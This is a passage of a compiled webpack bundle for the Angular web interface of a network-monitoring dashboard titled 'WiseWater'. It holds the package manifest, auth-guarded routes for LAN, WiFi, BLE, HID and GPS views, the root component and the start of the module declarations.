(window["webpackJsonp"] = window["webpackJsonp"] || []).push([["main"],{

/***/ "./package.json":
/*!**********************!*\
  !*** ./package.json ***!
  \**********************/
/*! exports provided: name, version, requires, scripts, private, dependencies, devDependencies, default */
/***/ (function(module) {

module.exports = {"name":"ui","version":"1.3.0","requires":"2.24","scripts":{"recover":"python ../tools/recover_ui.py","ng":"node ./scripts/run-ng.js","start":"npm run recover && node ./scripts/run-ng.js serve","build":"npm run recover && node ./scripts/run-ng.js build && node ./scripts/publish-embedded.js","build:embedded":"npm run build","test":"npm run recover && node ./scripts/run-ng.js test","lint":"npm run recover && node ./scripts/run-ng.js lint","e2e":"npm run recover && node ./scripts/run-ng.js e2e"},"private":true,"dependencies":{"@angular/animations":"^7.2.9","@angular/cdk":"^7.3.4","@angular/common":"~7.1.0","@angular/compiler":"~7.1.0","@angular/core":"~7.1.0","@angular/forms":"~7.1.0","@angular/material":"^7.3.4","@angular/platform-browser":"~7.1.0","@angular/platform-browser-dynamic":"~7.1.0","@angular/router":"~7.1.0","@ng-bootstrap/ng-bootstrap":"^4.0.1","@types/jquery":"^3.3.29","add":"^2.0.6","bootstrap":"^4.2.1","compare-versions":"^3.4.0","core-js":"^2.5.4","highlight.js":"^9.15.6","jquery":"^3.4.1","ng":"0.0.0","ngx-highlightjs":"^3.0.3","ngx-toastr":"^10.0.2","rxjs":"^6.3.3","rxjs-compat":"6.3.3","tar":">=4.4.2","tslib":"^1.9.0","url-parse":"^1.4.4","yarn":"^1.13.0","zone.js":"~0.8.26"},"devDependencies":{"@angular-devkit/build-angular":"^0.13.9","@angular/cli":"^7.3.10","@angular/compiler-cli":"^7.2.8","@angular/language-service":"~7.1.0","@types/jasmine":"~2.8.8","@types/jasminewd2":"~2.0.3","@types/node":"^8.9.5","codelyzer":"~4.5.0","jasmine-core":"~2.99.1","jasmine-spec-reporter":"~4.2.1","karma":"^4.1.0","karma-chrome-launcher":"~2.2.0","karma-coverage-istanbul-reporter":"~2.0.1","karma-jasmine":"~1.1.2","karma-jasmine-html-reporter":"^0.2.2","protractor":"~5.4.0","sass":"^1.77.8","tar":">=4.4.2","ts-node":"~7.0.0","tslint":"~5.11.0","typescript":"~3.1.6"}};

/***/ }),

/***/ "./src/$$_lazy_route_resource lazy recursive":
/*!**********************************************************!*\
  !*** ./src/$$_lazy_route_resource lazy namespace object ***!
  \**********************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

function webpackEmptyAsyncContext(req) {
	// Here Promise.resolve().then() is used instead of new Promise() to prevent
	// uncaught exception popping up in devtools
	return Promise.resolve().then(function() {
		var e = new Error("Cannot find module '" + req + "'");
		e.code = 'MODULE_NOT_FOUND';
		throw e;
	});
}
webpackEmptyAsyncContext.keys = function() { return []; };
webpackEmptyAsyncContext.resolve = webpackEmptyAsyncContext;
module.exports = webpackEmptyAsyncContext;
webpackEmptyAsyncContext.id = "./src/$$_lazy_route_resource lazy recursive";

/***/ }),

/***/ "./src/app/app-routing.module.ts":
/*!***************************************!*\
  !*** ./src/app/app-routing.module.ts ***!
  \***************************************/
/*! exports provided: AppRoutingModule */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "AppRoutingModule", function() { return AppRoutingModule; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _angular_router__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! @angular/router */ "./node_modules/@angular/router/fesm5/router.js");
/* harmony import */ var _guards_auth_guard__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! ./guards/auth.guard */ "./src/app/guards/auth.guard.ts");
/* harmony import */ var _components_login_login_component__WEBPACK_IMPORTED_MODULE_4__ = __webpack_require__(/*! ./components/login/login.component */ "./src/app/components/login/login.component.ts");
/* harmony import */ var _components_events_table_events_table_component__WEBPACK_IMPORTED_MODULE_5__ = __webpack_require__(/*! ./components/events-table/events-table.component */ "./src/app/components/events-table/events-table.component.ts");
/* harmony import */ var _components_lan_table_lan_table_component__WEBPACK_IMPORTED_MODULE_6__ = __webpack_require__(/*! ./components/lan-table/lan-table.component */ "./src/app/components/lan-table/lan-table.component.ts");
/* harmony import */ var _components_wifi_table_wifi_table_component__WEBPACK_IMPORTED_MODULE_7__ = __webpack_require__(/*! ./components/wifi-table/wifi-table.component */ "./src/app/components/wifi-table/wifi-table.component.ts");
/* harmony import */ var _components_ble_table_ble_table_component__WEBPACK_IMPORTED_MODULE_8__ = __webpack_require__(/*! ./components/ble-table/ble-table.component */ "./src/app/components/ble-table/ble-table.component.ts");
/* harmony import */ var _components_bluetooth_dashboard_bluetooth_dashboard_component__WEBPACK_IMPORTED_MODULE_9__ = __webpack_require__(/*! ./components/bluetooth-dashboard/bluetooth-dashboard.component */ "./src/app/components/bluetooth-dashboard/bluetooth-dashboard.component.ts");
/* harmony import */ var _components_findings_table_findings_table_component__WEBPACK_IMPORTED_MODULE_10__ = __webpack_require__(/*! ./components/findings-table/findings-table.component */ "./src/app/components/findings-table/findings-table.component.ts");
/* harmony import */ var _components_hid_table_hid_table_component__WEBPACK_IMPORTED_MODULE_11__ = __webpack_require__(/*! ./components/hid-table/hid-table.component */ "./src/app/components/hid-table/hid-table.component.ts");
/* harmony import */ var _components_position_position_component__WEBPACK_IMPORTED_MODULE_12__ = __webpack_require__(/*! ./components/position/position.component */ "./src/app/components/position/position.component.ts");
/* harmony import */ var _components_caplets_caplets_component__WEBPACK_IMPORTED_MODULE_13__ = __webpack_require__(/*! ./components/caplets/caplets.component */ "./src/app/components/caplets/caplets.component.ts");
/* harmony import */ var _components_advanced_advanced_component__WEBPACK_IMPORTED_MODULE_14__ = __webpack_require__(/*! ./components/advanced/advanced.component */ "./src/app/components/advanced/advanced.component.ts");















var routes = [
    { path: 'login', component: _components_login_login_component__WEBPACK_IMPORTED_MODULE_4__["LoginComponent"] },
    { path: 'events', component: _components_events_table_events_table_component__WEBPACK_IMPORTED_MODULE_5__["EventsTableComponent"], canActivate: [_guards_auth_guard__WEBPACK_IMPORTED_MODULE_3__["AuthGuard"]] },
    { path: 'lan', component: _components_lan_table_lan_table_component__WEBPACK_IMPORTED_MODULE_6__["LanTableComponent"], canActivate: [_guards_auth_guard__WEBPACK_IMPORTED_MODULE_3__["AuthGuard"]] },
    { path: 'ble', component: _components_ble_table_ble_table_component__WEBPACK_IMPORTED_MODULE_8__["BleTableComponent"], canActivate: [_guards_auth_guard__WEBPACK_IMPORTED_MODULE_3__["AuthGuard"]] },
    { path: 'bluetooth', component: _components_bluetooth_dashboard_bluetooth_dashboard_component__WEBPACK_IMPORTED_MODULE_9__["BluetoothDashboardComponent"], canActivate: [_guards_auth_guard__WEBPACK_IMPORTED_MODULE_3__["AuthGuard"]] },
    { path: 'findings', component: _components_findings_table_findings_table_component__WEBPACK_IMPORTED_MODULE_10__["FindingsTableComponent"], canActivate: [_guards_auth_guard__WEBPACK_IMPORTED_MODULE_3__["AuthGuard"]] },
    { path: 'wifi', component: _components_wifi_table_wifi_table_component__WEBPACK_IMPORTED_MODULE_7__["WifiTableComponent"], canActivate: [_guards_auth_guard__WEBPACK_IMPORTED_MODULE_3__["AuthGuard"]] },
    { path: 'hid', component: _components_hid_table_hid_table_component__WEBPACK_IMPORTED_MODULE_11__["HidTableComponent"], canActivate: [_guards_auth_guard__WEBPACK_IMPORTED_MODULE_3__["AuthGuard"]] },
    { path: 'gps', component: _components_position_position_component__WEBPACK_IMPORTED_MODULE_12__["PositionComponent"], canActivate: [_guards_auth_guard__WEBPACK_IMPORTED_MODULE_3__["AuthGuard"]] },
    { path: 'caplets', component: _components_caplets_caplets_component__WEBPACK_IMPORTED_MODULE_13__["CapletsComponent"], canActivate: [_guards_auth_guard__WEBPACK_IMPORTED_MODULE_3__["AuthGuard"]] },
    { path: 'advanced', component: _components_advanced_advanced_component__WEBPACK_IMPORTED_MODULE_14__["AdvancedComponent"], canActivate: [_guards_auth_guard__WEBPACK_IMPORTED_MODULE_3__["AuthGuard"]] },
    { path: 'advanced/:module', component: _components_advanced_advanced_component__WEBPACK_IMPORTED_MODULE_14__["AdvancedComponent"], canActivate: [_guards_auth_guard__WEBPACK_IMPORTED_MODULE_3__["AuthGuard"]] },
    { path: '**', redirectTo: 'events' }
];
var AppRoutingModule = /** @class */ (function () {
    function AppRoutingModule() {
    }
    AppRoutingModule = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["NgModule"])({
            imports: [_angular_router__WEBPACK_IMPORTED_MODULE_2__["RouterModule"].forRoot(routes, { useHash: true })],
            exports: [_angular_router__WEBPACK_IMPORTED_MODULE_2__["RouterModule"]]
        })
    ], AppRoutingModule);
    return AppRoutingModule;
}());



/***/ }),

/***/ "./src/app/app.component.html":
/*!************************************!*\
  !*** ./src/app/app.component.html ***!
  \************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<div class=\"container-fluid page\" id=\"container\" [class.paused]=\"api.isPaused()\">\r\n\r\n  <ui-main-header *ngIf=\"api.Ready()\"></ui-main-header>\r\n\r\n  <div class=\"container-fluid page-content\">\r\n  <router-outlet></router-outlet>\r\n  </div>\r\n\r\n</div>\r\n"

/***/ }),

/***/ "./src/app/app.component.scss":
/*!************************************!*\
  !*** ./src/app/app.component.scss ***!
  \************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "/* Colors */\n/* Fonts */\nbody {\n  background-color: rgba(38, 45, 53, 0.95);\n}\ndiv#container {\n  padding: 0;\n  margin: 0;\n}\ndiv#container.page {\n  height: calc(100% - 150px);\n}\n.page-content {\n  padding-top: 10px;\n  padding-left: 5px;\n  padding-right: 5px;\n}\n\n\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbInNyYy9hcHAvRDpcXGJldHRlcmNhcFxcbW9kdWxlc1xcdWlcXHdlYi1zcmMvc3JjXFxhcHBcXGFwcC5jb21wb25lbnQuc2NzcyIsInNyYy9hcHAvYXBwLmNvbXBvbmVudC5zY3NzIl0sIm5hbWVzIjpbXSwibWFwcGluZ3MiOiJBQUFBLFdBQUE7QUFDQSxVQUFBO0FBQ0E7RUFDRSx3Q0FBQTtBQ0NGO0FEQ0E7RUFDRSxVQUFBO0VBQ0EsU0FBQTtBQ0VGO0FEQUE7RUFDRSwwQkFBQTtBQ0dGO0FEREE7RUFDRSxpQkFBQTtFQUNBLGlCQUFBO0VBQ0Esa0JBQUE7QUNJRiIsImZpbGUiOiJzcmMvYXBwL2FwcC5jb21wb25lbnQuc2NzcyIsInNvdXJjZXNDb250ZW50IjpbIi8qIENvbG9ycyAqL1xyXG4vKiBGb250cyAqL1xyXG5ib2R5IHtcclxuICBiYWNrZ3JvdW5kLWNvbG9yOiByZ2JhKDM4LCA0NSwgNTMsIDAuOTUpO1xyXG59XHJcbmRpdiNjb250YWluZXIge1xyXG4gIHBhZGRpbmc6IDA7XHJcbiAgbWFyZ2luOiAwO1xyXG59XHJcbmRpdiNjb250YWluZXIucGFnZSB7XHJcbiAgaGVpZ2h0OiBjYWxjKDEwMCUgLSAxNTBweCk7XHJcbn1cclxuLnBhZ2UtY29udGVudCB7XHJcbiAgcGFkZGluZy10b3A6IDEwcHg7XHJcbiAgcGFkZGluZy1sZWZ0OiA1cHg7XHJcbiAgcGFkZGluZy1yaWdodDogNXB4O1xyXG59XHJcbi8qIyBzb3VyY2VNYXBwaW5nVVJMPWRhdGE6YXBwbGljYXRpb24vanNvbjtiYXNlNjQsZXlKMlpYSnphVzl1SWpvekxDSnpiM1Z5WTJWeklqcGJJaTlWYzJWeWN5OWxkbWxzYzI5amEyVjBMMEpoYUdGdGRYUXZUR0ZpTDJKbGRIUmxjbU5oY0M5MWFTOXpjbU12WVhCd0wyRndjQzVqYjIxd2IyNWxiblF1YzJOemN5SXNJaTlWYzJWeWN5OWxkbWxzYzI5amEyVjBMMEpoYUdGdGRYUXZUR0ZpTDJKbGRIUmxjbU5oY0M5MWFTOXpkR1JwYmlJc0luTnlZeTloY0hBdllYQndMbU52YlhCdmJtVnVkQzV6WTNOeklsMHNJbTVoYldWeklqcGJYU3dpYldGd2NHbHVaM01pT2lKQlFVRkJMRmRCUVVFN1FVRlJRU3hWUVVGQk8wRkRUa0U3UlVGRFNTeDNRMFJHWVR0QlJVZHFRanRCUkVWQk8wVkJRMGtzVlVGQlFUdEZRVU5CTEZOQlFVRTdRVU5EU2p0QlJFTkpPMFZCUTBrc01FSkJRVUU3UVVORFVqdEJSRWRCTzBWQlEwa3NhVUpCUVVFN1JVRkRRU3hwUWtGQlFUdEZRVU5CTEd0Q1FVRkJPMEZEUVVvaUxDSm1hV3hsSWpvaWMzSmpMMkZ3Y0M5aGNIQXVZMjl0Y0c5dVpXNTBMbk5qYzNNaUxDSnpiM1Z5WTJWelEyOXVkR1Z1ZENJNld5SXZLaUJEYjJ4dmNuTWdLaTljYmlSdFlXbHVRbUZqYTJkeWIzVnVaRG9nY21kaVlTZ3pPQ3cwTlN3MU15d3dMamsxS1R0Y2JpUmhZMmxrVDNKaGJtZGxPaUFqUmtRMVJqQXdPMXh1Skc1bGRFSnNkV1U2SXpReE5qbEZNVHRjYmlSaWIzSmtaWEpEYjJ4dmNreHBaMmgwT2lNek1UTXhNekU3WEc0a1lXTnBaRWR5WldWdU9pTTVOVVE0TlRVN1hHNGtaR0Z5YTFKbFpEb2pZbVl3TURBd08xeHVYRzR2S2lCR2IyNTBjeUFxTDF4dUpHWnZiblJHWVcxcGJIbFFjbWx0WVhKNU9pQmNJazUxYm1sMGIxd2lMQ0F0WVhCd2JHVXRjM2x6ZEdWdExDQkNiR2x1YTAxaFkxTjVjM1JsYlVadmJuUXNJRndpVTJWbmIyVWdWVWxjSWl3Z1VtOWliM1J2TENCY0lraGxiSFpsZEdsallTQk9aWFZsWENJc0lFRnlhV0ZzTENCellXNXpMWE5sY21sbUxDQmNJa0Z3Y0d4bElFTnZiRzl5SUVWdGIycHBYQ0lzSUZ3aVUyVm5iMlVnVlVrZ1JXMXZhbWxjSWl3Z1hDSlRaV2R2WlNCVlNTQlRlVzFpYjJ4Y0lpd2dKMDV2ZEc4Z1EyOXNiM0lnUlcxdmFta25JQ0ZrWldaaGRXeDBPMXh1SkdadmJuUlhaV2xuYUhST2IzSnRZV3c2TkRBd08xeHVKR1p2Ym5SVGFYcGxPaTQ1Y21WdE8xeHVKR3hwYm1WSVpXbG5hSFE2TVM0MWNtVnRPMXh1SWl3aVFHbHRjRzl5ZENBbmRtRnlhV0ZpYkdWekp6dGNibHh1WW05a2VTQjdYRzRnSUNBZ1ltRmphMmR5YjNWdVpDMWpiMnh2Y2pvZ0pHMWhhVzVDWVdOclozSnZkVzVrTzF4dWZWeHVYRzVrYVhZalkyOXVkR0ZwYm1WeWUxeHVJQ0FnSUhCaFpHUnBibWM2TUR0Y2JpQWdJQ0J0WVhKbmFXNDZNRHRjYmx4dUlDQWdJQ1l1Y0dGblpTQjdYRzRnSUNBZ0lDQWdJR2hsYVdkb2REb2dZMkZzWXlneE1EQWxJQzBnTVRVd2NIZ3BPMXh1SUNBZ0lIMWNibjFjYmx4dUxuQmhaMlV0WTI5dWRHVnVkQ0I3WEc0Z0lDQWdjR0ZrWkdsdVp5MTBiM0E2TVRCd2VEc2dYRzRnSUNBZ2NHRmtaR2x1Wnkxc1pXWjBPalZ3ZURzZ1hHNGdJQ0FnY0dGa1pHbHVaeTF5YVdkb2REb2dOWEI0TzF4dWZWeHVJaXdpTHlvZ1EyOXNiM0p6SUNvdlhHNHZLaUJHYjI1MGN5QXFMMXh1WW05a2VTQjdYRzRnSUdKaFkydG5jbTkxYm1RdFkyOXNiM0k2SUhKblltRW9NemdzSURRMUxDQTFNeXdnTUM0NU5TazdYRzU5WEc1Y2JtUnBkaU5qYjI1MFlXbHVaWElnZTF4dUlDQndZV1JrYVc1bk9pQXdPMXh1SUNCdFlYSm5hVzQ2SURBN1hHNTlYRzVrYVhZalkyOXVkR0ZwYm1WeUxuQmhaMlVnZTF4dUlDQm9aV2xuYUhRNklHTmhiR01vTVRBd0pTQXRJREUxTUhCNEtUdGNibjFjYmx4dUxuQmhaMlV0WTI5dWRHVnVkQ0I3WEc0Z0lIQmhaR1JwYm1jdGRHOXdPaUF4TUhCNE8xeHVJQ0J3WVdSa2FXNW5MV3hsWm5RNklEVndlRHRjYmlBZ2NHRmtaR2x1WnkxeWFXZG9kRG9nTlhCNE8xeHVmU0pkZlE9PSAqLyIsIi8qIENvbG9ycyAqL1xuLyogRm9udHMgKi9cbmJvZHkge1xuICBiYWNrZ3JvdW5kLWNvbG9yOiByZ2JhKDM4LCA0NSwgNTMsIDAuOTUpO1xufVxuXG5kaXYjY29udGFpbmVyIHtcbiAgcGFkZGluZzogMDtcbiAgbWFyZ2luOiAwO1xufVxuXG5kaXYjY29udGFpbmVyLnBhZ2Uge1xuICBoZWlnaHQ6IGNhbGMoMTAwJSAtIDE1MHB4KTtcbn1cblxuLnBhZ2UtY29udGVudCB7XG4gIHBhZGRpbmctdG9wOiAxMHB4O1xuICBwYWRkaW5nLWxlZnQ6IDVweDtcbiAgcGFkZGluZy1yaWdodDogNXB4O1xufVxuXG4iXX0= */"

/***/ }),

/***/ "./src/app/app.component.ts":
/*!**********************************!*\
  !*** ./src/app/app.component.ts ***!
  \**********************************/
/*! exports provided: AppComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "AppComponent", function() { return AppComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_platform_browser__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/platform-browser */ "./node_modules/@angular/platform-browser/fesm5/platform-browser.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _angular_router__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! @angular/router */ "./node_modules/@angular/router/fesm5/router.js");
/* harmony import */ var _environments_environment__WEBPACK_IMPORTED_MODULE_4__ = __webpack_require__(/*! ../environments/environment */ "./src/environments/environment.ts");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_5__ = __webpack_require__(/*! ./services/api.service */ "./src/app/services/api.service.ts");






var POLLING_INTERVAL = 1000;
var AppComponent = /** @class */ (function () {
    function AppComponent(api, router, titleService) {
        var _this = this;
        this.api = api;
        this.router = router;
        this.titleService = titleService;
        this.api.onLoggedIn.subscribe(function () {
            console.log("logged in");
            _this.session = _this.api.session;
            _this.sessionSubscription = _this.api.pollSession().subscribe(function (session) { _this.session = session; });
            _this.eventsSubscription = _this.api.pollEvents().subscribe(function (events) { });
        });
        this.api.onLoggedOut.subscribe(function (error) {
            console.log("logged out");
            _this.session = null;
            if (_this.sessionSubscription) {
                _this.sessionSubscription.unsubscribe();
                _this.sessionSubscription = null;
            }
            if (_this.eventsSubscription) {
                _this.eventsSubscription.unsubscribe();
                _this.eventsSubscription = null;
            }
            _this.router.navigateByUrl("/login");
        });
    }
    AppComponent.prototype.ngOnInit = function () {
        this.titleService.setTitle('WiseWater ' + _environments_environment__WEBPACK_IMPORTED_MODULE_4__["environment"].name + ' ' + _environments_environment__WEBPACK_IMPORTED_MODULE_4__["environment"].version);
    };
    AppComponent.prototype.ngOnDestroy = function () {
    };
    AppComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_2__["Component"])({
            selector: 'ui-root',
            template: __webpack_require__(/*! ./app.component.html */ "./src/app/app.component.html"),
            styles: [__webpack_require__(/*! ./app.component.scss */ "./src/app/app.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_api_service__WEBPACK_IMPORTED_MODULE_5__["ApiService"], _angular_router__WEBPACK_IMPORTED_MODULE_3__["Router"], _angular_platform_browser__WEBPACK_IMPORTED_MODULE_1__["Title"]])
    ], AppComponent);
    return AppComponent;
}());



/***/ }),

/***/ "./src/app/app.module.ts":
/*!*******************************!*\
  !*** ./src/app/app.module.ts ***!
  \*******************************/
/*! exports provided: hljsLanguages, AppModule */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "hljsLanguages", function() { return hljsLanguages; });
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "AppModule", function() { return AppModule; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var ngx_highlightjs__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! ngx-highlightjs */ "./node_modules/ngx-highlightjs/fesm5/ngx-highlightjs.js");
/* harmony import */ var highlight_js_lib_languages_json__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! highlight.js/lib/languages/json */ "./node_modules/highlight.js/lib/languages/json.js");
/* harmony import */ var highlight_js_lib_languages_json__WEBPACK_IMPORTED_MODULE_2___default = /*#__PURE__*/__webpack_require__.n(highlight_js_lib_languages_json__WEBPACK_IMPORTED_MODULE_2__);
/* harmony import */ var _angular_platform_browser__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! @angular/platform-browser */ "./node_modules/@angular/platform-browser/fesm5/platform-browser.js");
/* harmony import */ var _angular_forms__WEBPACK_IMPORTED_MODULE_4__ = __webpack_require__(/*! @angular/forms */ "./node_modules/@angular/forms/fesm5/forms.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_5__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _app_routing_module__WEBPACK_IMPORTED_MODULE_6__ = __webpack_require__(/*! ./app-routing.module */ "./src/app/app-routing.module.ts");
/* harmony import */ var _angular_common_http__WEBPACK_IMPORTED_MODULE_7__ = __webpack_require__(/*! @angular/common/http */ "./node_modules/@angular/common/fesm5/http.js");
/* harmony import */ var _ng_bootstrap_ng_bootstrap__WEBPACK_IMPORTED_MODULE_8__ = __webpack_require__(/*! @ng-bootstrap/ng-bootstrap */ "./node_modules/@ng-bootstrap/ng-bootstrap/fesm5/ng-bootstrap.js");
/* harmony import */ var _angular_platform_browser_animations__WEBPACK_IMPORTED_MODULE_9__ = __webpack_require__(/*! @angular/platform-browser/animations */ "./node_modules/@angular/platform-browser/fesm5/animations.js");
/* harmony import */ var ngx_toastr__WEBPACK_IMPORTED_MODULE_10__ = __webpack_require__(/*! ngx-toastr */ "./node_modules/ngx-toastr/fesm5/ngx-toastr.js");
/* harmony import */ var _app_component__WEBPACK_IMPORTED_MODULE_11__ = __webpack_require__(/*! ./app.component */ "./src/app/app.component.ts");
/* harmony import */ var _components_login_login_component__WEBPACK_IMPORTED_MODULE_12__ = __webpack_require__(/*! ./components/login/login.component */ "./src/app/components/login/login.component.ts");
/* harmony import */ var _components_main_header_main_header_component__WEBPACK_IMPORTED_MODULE_13__ = __webpack_require__(/*! ./components/main-header/main-header.component */ "./src/app/components/main-header/main-header.component.ts");
/* harmony import */ var _components_events_table_events_table_component__WEBPACK_IMPORTED_MODULE_14__ = __webpack_require__(/*! ./components/events-table/events-table.component */ "./src/app/components/events-table/events-table.component.ts");
/* harmony import */ var _components_event_event_component__WEBPACK_IMPORTED_MODULE_15__ = __webpack_require__(/*! ./components/event/event.component */ "./src/app/components/event/event.component.ts");
/* harmony import */ var _components_lan_table_lan_table_component__WEBPACK_IMPORTED_MODULE_16__ = __webpack_require__(/*! ./components/lan-table/lan-table.component */ "./src/app/components/lan-table/lan-table.component.ts");
/* harmony import */ var _components_wifi_table_wifi_table_component__WEBPACK_IMPORTED_MODULE_17__ = __webpack_require__(/*! ./components/wifi-table/wifi-table.component */ "./src/app/components/wifi-table/wifi-table.component.ts");
/* harmony import */ var _components_ble_table_ble_table_component__WEBPACK_IMPORTED_MODULE_18__ = __webpack_require__(/*! ./components/ble-table/ble-table.component */ "./src/app/components/ble-table/ble-table.component.ts");
/* harmony import */ var _components_bluetooth_dashboard_bluetooth_dashboard_component__WEBPACK_IMPORTED_MODULE_19__ = __webpack_require__(/*! ./components/bluetooth-dashboard/bluetooth-dashboard.component */ "./src/app/components/bluetooth-dashboard/bluetooth-dashboard.component.ts");
/* harmony import */ var _components_findings_table_findings_table_component__WEBPACK_IMPORTED_MODULE_20__ = __webpack_require__(/*! ./components/findings-table/findings-table.component */ "./src/app/components/findings-table/findings-table.component.ts");
/* harmony import */ var _components_hid_table_hid_table_component__WEBPACK_IMPORTED_MODULE_21__ = __webpack_require__(/*! ./components/hid-table/hid-table.component */ "./src/app/components/hid-table/hid-table.component.ts");
/* harmony import */ var _components_position_position_component__WEBPACK_IMPORTED_MODULE_22__ = __webpack_require__(/*! ./components/position/position.component */ "./src/app/components/position/position.component.ts");
/* harmony import */ var _components_caplets_caplets_component__WEBPACK_IMPORTED_MODULE_23__ = __webpack_require__(/*! ./components/caplets/caplets.component */ "./src/app/components/caplets/caplets.component.ts");
/* harmony import */ var _components_advanced_advanced_component__WEBPACK_IMPORTED_MODULE_24__ = __webpack_require__(/*! ./components/advanced/advanced.component */ "./src/app/components/advanced/advanced.component.ts");
/* harmony import */ var _components_signal_indicator_signal_indicator_component__WEBPACK_IMPORTED_MODULE_25__ = __webpack_require__(/*! ./components/signal-indicator/signal-indicator.component */ "./src/app/components/signal-indicator/signal-indicator.component.ts");
/* harmony import */ var _components_sortable_column_sortable_column_component__WEBPACK_IMPORTED_MODULE_26__ = __webpack_require__(/*! ./components/sortable-column/sortable-column.component */ "./src/app/components/sortable-column/sortable-column.component.ts");
/* harmony import */ var _components_omnibar_omnibar_component__WEBPACK_IMPORTED_MODULE_27__ = __webpack_require__(/*! ./components/omnibar/omnibar.component */ "./src/app/components/omnibar/omnibar.component.ts");
/* harmony import */ var _components_search_pipe__WEBPACK_IMPORTED_MODULE_28__ = __webpack_require__(/*! ./components/search.pipe */ "./src/app/components/search.pipe.ts");
/* harmony import */ var _components_alive_pipe__WEBPACK_IMPORTED_MODULE_29__ = __webpack_require__(/*! ./components/alive.pipe */ "./src/app/components/alive.pipe.ts");
/* harmony import */ var _components_unbash_pipe__WEBPACK_IMPORTED_MODULE_30__ = __webpack_require__(/*! ./components/unbash.pipe */ "./src/app/components/unbash.pipe.ts");
/* harmony import */ var _components_size_pipe__WEBPACK_IMPORTED_MODULE_31__ = __webpack_require__(/*! ./components/size.pipe */ "./src/app/components/size.pipe.ts");
/* harmony import */ var _components_modicon_pipe__WEBPACK_IMPORTED_MODULE_32__ = __webpack_require__(/*! ./components/modicon.pipe */ "./src/app/components/modicon.pipe.ts");
/* harmony import */ var _components_rectime_pipe__WEBPACK_IMPORTED_MODULE_33__ = __webpack_require__(/*! ./components/rectime.pipe */ "./src/app/components/rectime.pipe.ts");


































function hljsLanguages() {
    return [
        { name: 'json', func: highlight_js_lib_languages_json__WEBPACK_IMPORTED_MODULE_2___default.a }
    ];
}
var AppModule = /** @class */ (function () {
    function AppModule() {
    }
    AppModule = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_5__["NgModule"])({
            declarations: [
                _app_component__WEBPACK_IMPORTED_MODULE_11__["AppComponent"],
                _components_login_login_component__WEBPACK_IMPORTED_MODULE_12__["LoginComponent"],
                _components_main_header_main_header_component__WEBPACK_IMPORTED_MODULE_13__["MainHeaderComponent"],
                _components_events_table_events_table_component__WEBPACK_IMPORTED_MODULE_14__["EventsTableComponent"],
                _components_event_event_component__WEBPACK_IMPORTED_MODULE_15__["EventComponent"],
                _components_lan_table_lan_table_component__WEBPACK_IMPORTED_MODULE_16__["LanTableComponent"],
                _components_ble_table_ble_table_component__WEBPACK_IMPORTED_MODULE_18__["BleTableComponent"],
                _components_bluetooth_dashboard_bluetooth_dashboard_component__WEBPACK_IMPORTED_MODULE_19__["BluetoothDashboardComponent"],
                _components_findings_table_findings_table_component__WEBPACK_IMPORTED_MODULE_20__["FindingsTableComponent"],
                _components_hid_table_hid_table_component__WEBPACK_IMPORTED_MODULE_21__["HidTableComponent"],
                _components_position_position_component__WEBPACK_IMPORTED_MODULE_22__["PositionComponent"],
                _components_wifi_table_wifi_table_component__WEBPACK_IMPORTED_MODULE_17__["WifiTableComponent"],
                _components_advanced_advanced_component__WEBPACK_IMPORTED_MODULE_24__["AdvancedComponent"],
                _components_caplets_caplets_component__WEBPACK_IMPORTED_MODULE_23__["CapletsComponent"],
                _components_omnibar_omnibar_component__WEBPACK_IMPORTED_MODULE_27__["OmnibarComponent"],
                _components_signal_indicator_signal_indicator_component__WEBPACK_IMPORTED_MODULE_25__["SignalIndicatorComponent"],
                _components_sortable_column_sortable_column_component__WEBPACK_IMPORTED_MODULE_26__["SortableColumnComponent"],
                _components_search_pipe__WEBPACK_IMPORTED_MODULE_28__["SearchPipe"],
                _components_alive_pipe__WEBPACK_IMPORTED_MODULE_29__["AlivePipe"],
